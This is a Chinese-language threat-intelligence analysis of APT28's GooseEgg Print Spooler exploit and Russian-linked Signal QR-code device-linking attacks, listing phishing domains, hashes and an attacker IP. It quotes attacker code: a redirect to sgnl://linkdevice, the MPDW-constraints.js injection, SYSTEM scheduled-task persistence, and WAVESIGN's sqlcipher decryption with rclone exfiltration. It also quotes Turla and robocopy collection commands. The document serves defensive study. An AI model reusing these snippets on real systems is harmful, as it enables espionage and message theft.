# [APT] APT28 Forest Blizzard GooseEgg提权与恶意二维码劫持Signal关联设备

* **攻击类型**：APT 国家级间谍与后渗透提权窃密（Windows Print Spooler 本地提权漏洞利用 + 即时通讯「已关联设备」恶意二维码钓鱼劫持 + Signal 本地数据库窃取）
* **活跃时间与地区**：
  * **GooseEgg 提权行动**：至少自 2020 年 6 月（可能早至 2019 年 4 月）起持续活跃至 2024 年 4 月披露；主要针对乌克兰、西欧和北美地区的政府部门、非政府组织（NGO）、教育及交通运输机构，以及全球能源、媒体、IT 与体育组织。
  * **Signal 恶意二维码与数据库窃密行动**：2022 年至 2025 年 2 月披露持续活跃；主要针对乌克兰军方人员、政界人士、记者、活动人士等高价值目标，活动聚焦乌克兰战场及欧洲/区域涉俄情报目标。
  * **本地关联实样**：`2026-03-20` 捕获（`live_malwarebazaar`）。
* **涉事软件与样本**：
  * **关联威胁组织**：俄罗斯总参谋部情报总局（GRU）第 26165 部队 **`Forest Blizzard`**（别名 `APT28`、`STRONTIUM`、`Sednit`、`Sofacy`、`Fancy Bear`）；Signal 专项行动涉及俄罗斯关联组织 **`UNC5792`**（部分重叠 CERT-UA `UAC-0195`）、**`UNC4221`**（CERT-UA `UAC-0185`）、**`APT44`**（`Sandworm` / `Seashell Blizzard`，GRU GTsST）、俄罗斯 FSB 第 16 中心 **`Turla`**、白俄罗斯关联组织 **`UNC1151`**，以及针对 WhatsApp 关联设备的 **`COLDRIVER`**（`UNC4057` / `Star Blizzard`）。
  * **受影响软件与利用漏洞**：Windows Print Spooler 服务提权漏洞 `CVE-2022-38028`（另提及常规利用 `CVE-2023-23397` 及关联 PrintNightmare `CVE-2021-34527` / `CVE-2021-1675`）；Signal Messenger（Android / iOS / Signal Desktop，滥用「Linked Devices / 已关联设备」功能）、WhatsApp、Telegram；仿冒乌克兰炮兵引导软件 `Kropyva`（及其联网组件 `teneta`）。
  * **恶意工具与组件**：`GooseEgg`（`HackTool:Win64/GooseEgg`：`justice.exe`、`DefragmentSrv.exe`、`justice.pdb`）、`wayzgoose.dll` / `wayzgoose23.dll`（`wayzgoose.pdb`）、批处理脚本 `execute.bat` / `doit.bat` / `servtask.bat`、恶意篡改脚本 `MPDW-constraints.js`；JS 地理定位收集载荷 `PINPOINT`；Signal 窃密工具 `WAVESIGN`（含 `sqlcipher.exe`、`sqldiff.exe`、Rclone `rc.exe`）、Android 恶意软件 `Infamous Chisel`、Turla PowerShell 窃密脚本、UNC1151 `Robocopy` 暂存命令。
  * **钓鱼域名与 C2/基础设施**：
    * `UNC5792` 假群组邀请域名：`add-signal-group[.]com`、`add-signal-groups[.]com`、`group-signal[.]com`、`groups-signal[.]site`、`signal-device-off[.]online`、`signal-group-add[.]com`、`signal-group[.]site`、`signal-group[.]tech`、`signal-groups-add[.]com`、`signal-groups[.]site`、`signal-groups[.]tech`、`signal-security[.]online`、`signal-security[.]site`、`signalgroup[.]site`、`signals-group[.]com`。
    * `UNC4221` 钓鱼与 Kropyva 仿冒域名：`signal-confirm[.]site`、`confirm-signal[.]site`（设备关联指引钓鱼页）；`signal-protect[.]host`（2022 年仿冒 Signal 安全告警）；`teneta.join-group[.]online`、`teneta.add-group[.]site`、`group-teneta[.]online`、`teneta[.]group`、`group.kropyva[.]site`、`helperanalytics[.]ru`。
    * `APT44` 动态二维码节点：`150.107.31[.]194:18000`。
  * **高危权限与系统篡改**：Windows `SYSTEM` 级权限执行、对象管理器 `C:` 符号链接劫持、计划任务 `\Microsoft\Windows\WinSrv` 持久化、注册表 `HKCU\Software\Classes\CLSID\{026CC6D7-34B2-33D5-B551-CA31EB6CE345}\Server` 与自定义协议 `HKCU\Software\Classes\PROTOCOLS\Handler\rogue`、浏览器 GeoLocation API 地理定位权限、Signal「已关联设备」全量新消息实时同步权限。
  * **哈希与本地样本归档**：
    * `execute.bat` / `doit.bat` / `servtask.bat`（SHA-256）：`7d51e5cc51c43da5deae5fbc2dce9b85c0656c465bb25ab6bd063a503c1806a9`
    * `DefragmentSrv.exe`（GooseEgg，SHA-256）：`c60ead92cd376b689d1b4450f2578b36ea0bf64f3963cfa5546279fa4424c2a5`
    * `justice.exe`（GooseEgg，SHA-256）：`6b311c0a977d21e772ac4e99762234da852bbf84293386fbe78622a96c0b052f`
    * `wayzgoose[%n].dll`（SHA-256）：`41a9784f8787ed86f1e5d20f9895059dac7a030d8d6e426b9ddcaf547c3393aa`
    * `UNC5792` 篡改群组邀请 HTML（MD5）：`e078778b62796bab2d7ab2b04d6b01bf`
    * `APT44` `WAVESIGN` 批处理脚本（MD5）：`a97a28276e4f88134561d938f60db495`、`b379d8f583112cad3cf60f95ab3a67fd`、`b27ff24870d93d651ee1d8e06276fa98`
    * **关联本地已下载实样**（`WindowsUpdateDiagnostic.xml.LNK`，1,066 字节）：SHA-256 `54c6c97c13496805d91230ab37f447f0eb7b40b212e65a13b753c55fd9f2200a`；样本总库路径 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT28_(Forest_Blizzard)_54c6c97c1349_54c6c97c13496805d91230ab37f447f0eb7b40b212e65a13b753c55fd9f2200a.zip` 与 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT28_(Forest_Blizzard)_54c6c97c13496805.lnk`。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：初始接触与伪装诱饵投递（恶意二维码钓鱼页 / 战场近距离接触 / LNK 诱饵）

* **行为序列与强迫交互**：
  1. **远程钓鱼场景（UNC5792）**：攻击者在仿冒域名（如 `signal-groups[.]tech`）上托管与官方 Signal 群组邀请页面外观完全一致的网页，通过鱼叉式钓鱼向乌克兰及欧美目标投递「加入可信联系人 Signal 群组」的链接。
  2. **军事应用与安全告警场景（UNC4221）**：针对乌克兰武装部队人员，攻击者搭建仿冒乌军炮兵火控系统 `Kropyva` 联网组件 `Teneta` 的钓鱼页面（如 `teneta.add-group[.]site`），或直接将诱饵伪装成受信任联系人的群聊邀请；在 2022 年早期行动中，则将钓鱼页伪装为 Signal 官方安全告警（如 `signal-protect[.]host`）。
  3. **战场近距离物理接触场景（APT44 / Sandworm）**：俄军前线部队在战场上缴获未锁定或已解锁的乌军人员移动设备后，直接利用 `APT44` 在 `150.107.31[.]194:18000` 动态生成的设备配对二维码进行近距离物理扫码接入。
  4. **桌面端附件投递与系统诊断伪装（APT28 本地实样）**：在面向 Windows 终端的鱼叉式投递中，攻击者伪造系统诊断快捷方式文件 `WindowsUpdateDiagnostic.xml.LNK`（1,066 字节）诱导用户双击触发后续执行链。
* **真实诱骗原话 / 界面文案**：

> **【钓鱼页面按钮与提示文案（UNC4221 Kropyva 仿冒页 `teneta.add-group[.]site`）】**
> * `"Авторизуватись у Signal"`（乌克兰语直译：「登录到 Signal」/「在 Signal 中授权」）
>
> **【原文转述话术（UNC5792 & UNC4221 远程钓鱼主题）】**
> * 钓鱼网页将设备绑定二维码伪装成合法的 Signal 群组邀请（"group invites"）、受信任联系人发来的入群链接、Signal 官方安全告警（"security alert"）、Signal 官方网站的合法设备配对指引（"legitimate device pairing instructions from the Signal website"），以及乌克兰军方专用应用 Kropyva（`Teneta` 组件）的登录与加群页面。

---

#### 阶段 2：端内强迫交互与设备关联劫持（URI 重定向与二维码静默配对）

* **行为序列与强迫交互**：
  1. 受害者在手机或浏览器中打开 UNC5792 伪造的群组邀请页后，页面内被篡改的 JavaScript `doRedirect()` 函数在 `window.onload` 时自动触发，将原本应跳转入群的 `sgnl://signal.group/...` URI 替换为绑定新设备的协议链接 `sgnl://linkdevice?uuid=...&pub_key=...`，或直接引导跳转至托管恶意二维码的页面。
  2. 在 UNC4221 变体中，部分钓鱼站点将受害者二次重定向至仿冒 Signal 官方「设备关联操作指引」的二级钓鱼域名（如 `signal-confirm[.]site`），部分则在 Kropyva 主题首页点击 `"Авторизуватись у Signal"` 后直接展示恶意二维码。
  3. 受害者使用自身 Signal 客户端扫描该二维码或点击跳转确认后，即将攻击者控制的 Signal 桌面/云端实例静默绑定为账户的「已关联设备（Linked Device）」。
  4. 与此同时，UNC4221 钓鱼页面加载轻量级 JavaScript 载荷 `PINPOINT`，调用浏览器 `GeoLocation API` 收集受害者的基础设备信息与精确地理位置数据。
* **真实诱骗原话 / 界面文案**：
* **真实诱骗原话 / 界面文案**：原文未披露本阶段除 `"Авторизуватись у Signal"` 外的额外逐字对话文本；恶意二维码在交互层面完全伪装为正常的加群/授权流程，利用 Signal 原生「已关联设备」授权确认完成绑定。

---

#### 阶段 3：桌面端后渗透提权与持久化（GooseEgg 利用 CVE-2022-38028 获取 SYSTEM 权限）

* **行为序列与强迫交互**：
  1. 在已获得初始立足点的乌克兰、西欧和北美目标 Windows 主机上，Forest Blizzard（APT28）释放批处理部署脚本 `execute.bat` 或 `doit.bat`。
  2. 部署脚本写出用于导出并压缩注册表配置单元的辅助脚本 `servtask.bat`，并在本地创建每分钟以 `SYSTEM` 身份执行的计划任务 `\Microsoft\Windows\WinSrv`（`schtasks /Create /RU SYSTEM /TN \Microsoft\Windows\WinSrv /TR C:\ProgramData\servtask.bat /SC MINUTE`）实现持久化。
  3. 批处理脚本调用配对的 GooseEgg 主程序（`justice.exe` 或 `DefragmentSrv.exe`）。该二进制文件支持四条执行路径：路径一返回自定义版本码 `0x6009F49F` 后退出；路径二与三触发提权漏洞并加载指定 DLL 或可执行文件；路径四运行 `whoami` 验证是否成功获取高权限。
  4. GooseEgg 在 `C:\ProgramData\` 下从硬编码厂商列表（`Microsoft`、`Adobe`、`Comms`、`Intel`、`Kaspersky Lab`、`Bitdefender`、`ESET`、`NVIDIA`、`UbiSoft`、`Steam`）中选取一个子目录，并创建格式为 `v%u.%02u.%04u` 的随机版本号子目录（如 `C:\ProgramData\Adobe\v2.116.4405`）。
  5. 随后将系统驱动存储中的 `C:\Windows\System32\DriverStore\FileRepository\pnms003.inf_*` 与 `pnms009.inf_*` 复制到上述攻击者可控目录中。
  6. GooseEgg 在当前用户注册表 `HKCU\Software\Classes\` 下写入自定义搜索协议 `rogue`（如 `rogue9471`）并注册关联 COM 服务器 CLSID `{026CC6D7-34B2-33D5-B551-CA31EB6CE345}`（指向 `wayzgoose.dll`）。
  7. 漏洞利用模块在 Windows 对象管理器中替换 `C:` 盘符号链接，使其指向攻击者新建的 `ProgramData` 子目录，并修改该目录内 `MPDW-constraints.js` 中的 `convertDevModeToPrintTicket` 函数，插入 `printTicket.XmlNode.load('rogue9471://go')`。
  8. 当 Print Spooler 服务（`spoolsv.exe`）在调用 `RpcEndDocPrinter` 期间加载被重定向的 `MPDW-constraints.js` 时，触发恶意 `rogue` 协议处理程序与 COM CLSID，直接在 `SYSTEM` 权限上下文中拉起载荷 `wayzgoose.dll`（如 `wayzgoose23.dll`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的界面交互话术（属无交互后渗透提权链）。

---

#### 阶段 4：窃密、实时消息同步与横向移动（凭证收割与 Signal 数据库窃取）

* **行为序列与强迫交互**：
  1. **GooseEgg 桌面端高权窃密**：获得 `SYSTEM` 权限的 `wayzgoose.dll` 作为通用启动器，按命令行参数启动后续后门、执行远程代码、横向移动，并配合 `servtask.bat` 导出并压缩敏感注册表配置单元（`.save`、`.zip`）以窃取系统及域凭据。
  2. **Signal 端到端加密消息实时同步窃听（UNC5792 / UNC4221 / APT44）**：恶意关联设备绑定成功后，无需入侵受害者手机操作系统，此后所有收发的端到端加密消息都会实时同步投递至攻击者控制的 Signal 实例；因缺乏集中化的设备异常告警，潜伏周期极长。
  3. **多组织 Signal 本地数据库专项窃取（APT44 / Turla / UNC1151）**：
     * **APT44（WAVESIGN 与 Infamous Chisel）**：在 Windows 端运行批处理脚本 `WAVESIGN`，调用 `sqlcipher.exe` 配合提取的密钥 `PRAGMA key="x'%key%'"` 解密本地 Signal Desktop 数据库（`db.sqlite`），结合 `sqldiff.exe` 计算新旧数据库增量差异，并通过 Rclone（`rc.exe`）将最新消息持续外传至云端路径 `si:SignalFresh/sqlorig`；在 Android 端则通过 `Infamous Chisel` 递归搜刮包括 Signal 在内的多款即时通讯软件本地数据库。
     * **Turla**：在后渗透阶段使用 PowerShell 脚本读取 `C:\Users\..\AppData\Roaming\SIGNAL\config.json` 与 `sql\db.sqlite`，打包为 `<ComputerName>_<rand>sig.zip` 后回传至其 DFS 共享服务器。
     * **UNC1151**：直接调用 `cmd.exe /C cd %appdata% && robocopy "%userprofile%\AppData\Roaming\Signal" C:\Users\Public\data\signa /S` 将 Signal Desktop 完整消息与附件目录暂存待外传。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的诱骗原话。

---

### 真实样本静态逆向与代码对抗特征

1. **UNC5792 恶意 Signal 群组邀请 JS 重定向篡改对比（`signal-groups[.]tech`）**
   * 正常 Signal 群组邀请跳转逻辑（提取 hash 并使用 `sgnl://signal.group/`）：
```javascript
function doRedirect() {
if (window.location.hash) {
var redirect = "sgnl://signal.group/" + window.location.hash
document.getElementById('go-to-group').href = redirect
window.location = redirect
} else {
document.getElementById('join-button').innerHTML = "No group found."
window.onload = doRedirect
```
   * UNC5792 篡改后的设备绑定跳转代码（硬编码攻击者实例 `uuid` 与 `pub_key`，改为调用 `sgnl://linkdevice`）：
```javascript
function doRedirect() {
var redirect = 'sgnl://linkdevice
uuid=h_8WKmzwam_jtUeoD_NQyg%3D%3D
pub_key=Ba0212mHrGIy4t%2FzCCkKkRKwiS0osyeLF4j1v8DKn%2Fg%2B'
//redirect=encodeURIComponent(redirect)
document.getElementById('go-to-group').href = redirect
window.location = redirect
window.onload = doRedirect
```

2. **GooseEgg（CVE-2022-38028）恶意 JavaScript 约束文件注入与持久化/注册表特征**
   * 篡改的 `MPDW-constraints.js` 补丁片段（在 `convertDevModeToPrintTicket` 中触发自定义协议 COM 组件）：
```javascript
function convertDevModeToPrintTicket(devModeProperties, scriptContext, printTicket)
{try{ printTicket.XmlNode.load('rogue9471://go'); } catch (e) {}
```
   * 计划任务持久化与注册表劫持关键路径：
     * 计划任务：`schtasks /Create /RU SYSTEM /TN \Microsoft\Windows\WinSrv /TR C:\ProgramData\servtask.bat /SC MINUTE`（亦见 `execute.bat` / `doit.bat`）
     * COM 服务器注册表键：`HKEY_CURRENT_USER\Software\Classes\CLSID\{026CC6D7-34B2-33D5-B551-CA31EB6CE345}\Server`（默认值为 `wayzgoose.dll`）
     * 自定义协议键：`HKEY_CURRENT_USER\Software\Classes\PROTOCOLS\Handler\rogue`（`CLSID` 指向 `{026CC6D7-34B2-33D5-B551-CA31EB6CE345}`）

3. **APT44 `WAVESIGN`、Turla 与 UNC1151 Signal Desktop 窃密脚本特征**
   * APT44 `WAVESIGN` 使用 `sqlcipher.exe` 解密并增量导出聊天记录后经 Rclone 外传：
```bat
if %proflag%==1 (
    C:\ProgramData\Signal\Storage\sqlcipher.exe %new% "PRAGMA key=""x'%key%'"";" ".recover" > NUL
    copy /y %new% C:\ProgramData\Signal\Storage\Signal\sqlorig\db.sqlite
    C:\ProgramData\Signal\Storage\rc.exe copy -P -I --log-file=C:\ProgramData\Signal\Storage\rclog.txt --log-level INFO C:\ProgramData\Signal\Storage\Signal\sqlorig si:SignalFresh/sqlorig
    del C:\ProgramData\Signal\Storage\Signal\log*
    rmdir /s /q C:\ProgramData\Signal\Storage\sql
    move C:\ProgramData\Signal\Storage\Signal\sql C:\ProgramData\Signal\Storage\sql
) ELSE (
    C:\ProgramData\Signal\Storage\sqlcipher.exe %old% "PRAGMA key=""x'%key%'"";" ".recover" > NUL
    C:\ProgramData\Signal\Storage\sqlcipher.exe %old% "PRAGMA key=""x'%key%'"";select count(*) from sqlite_master;ATTACH DATABASE '%old_dec%' AS plaintext KEY '';SELECT sqlcipher_export('plaintext');DETACH DATABASE plaintext;"
    C:\ProgramData\Signal\Storage\sqlcipher.exe %new% "PRAGMA key=""x'%key%'"";" ".recover" > NUL
    C:\ProgramData\Signal\Storage\sqlcipher.exe %new% "PRAGMA key=""x'%key%'"";select count(*) from sqlite_master;ATTACH DATABASE '%new_dec%' AS plaintext KEY '';SELECT sqlcipher_export('plaintext');DETACH DATABASE plaintext;"
    C:\ProgramData\Signal\Storage\sqldiff.exe --primarykey --vtab %old_dec% %new_dec% > %diff_name%
    del /s %old_dec% %new_dec%
    rmdir /s /q C:\ProgramData\Signal\Storage\sql
    move C:\ProgramData\Signal\Storage\Signal\sql C:\ProgramData\Signal\Storage\sql
    powershell -Command "move C:\ProgramData\Signal\Storage\log.tmp C:\ProgramData\Signal\Storage\Signal\log$(Get-Date -f """ddMMyyyyHHmmss""").tmp"
)
```
   * Turla PowerShell 打包脚本与 UNC1151 Robocopy 命令：
```powershell
Get-ChildItem "C:\Users\..\AppData\Roaming\SIGNAL\config.json" | Out-File $treslocal -Append
Get-ChildItem "C:\Users\..\AppData\Roaming\SIGNAL\sql\db.sqlite" | Out-File $treslocal -Append
$file1 = $ComputerName + "_" + $frand + "sig.zip"
Compress-Archive -Path "C:\Users\..\AppData\Roaming\SIGNAL\config.json" -DestinationPath $zipfile
Copy-Item -Path $zipfile -Destination $resfile -Force
```
```bat
C:\Windows\system32\cmd.exe /C cd %appdata% && robocopy "%userprofile%\AppData\Roaming\Signal" C:\Users\Public\data\signa /S
```

4. **本地实样静态边界（`WindowsUpdateDiagnostic.xml.LNK`）**
   * 本地归档的 `WindowsUpdateDiagnostic.xml.LNK`（SHA-256 `54c6c97c13496805d91230ab37f447f0eb7b40b212e65a13b753c55fd9f2200a`）文件大小 1,066 字节，具备标准 Windows LNK 文件头魔数 `4c000000011402...`，二进制可打印字符占比 0.371，静态字节中未包含明文命令字符串或外联 URL，呈现紧凑不透明二进制快捷方式载荷特征。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Microsoft Security Blog: Forest Blizzard GooseEgg Tool](https://www.microsoft.com/en-us/security/blog/2024/04/22/analyzing-forest-blizzards-custom-post-compromise-tool-for-exploiting-cve-2022-38028-to-obtain-credentials)
  * [Google GTIG: Russia Targeting Signal Messenger via QR Codes](https://cloud.google.com/blog/topics/threat-intelligence/russia-targeting-signal-messenger)
* **真实下载样本**：
  * `APT28 (Forest Blizzard)` `WindowsUpdateDiagnostic.xml.LNK`（来源池：`live_malwarebazaar` · 首次捕获：`2026-03-20`）
    * 完整 SHA-256：`54c6c97c13496805d91230ab37f447f0eb7b40b212e65a13b753c55fd9f2200a`
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT28_(Forest_Blizzard)_54c6c97c1349_54c6c97c13496805d91230ab37f447f0eb7b40b212e65a13b753c55fd9f2200a.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT28_(Forest_Blizzard)_54c6c97c13496805.lnk`
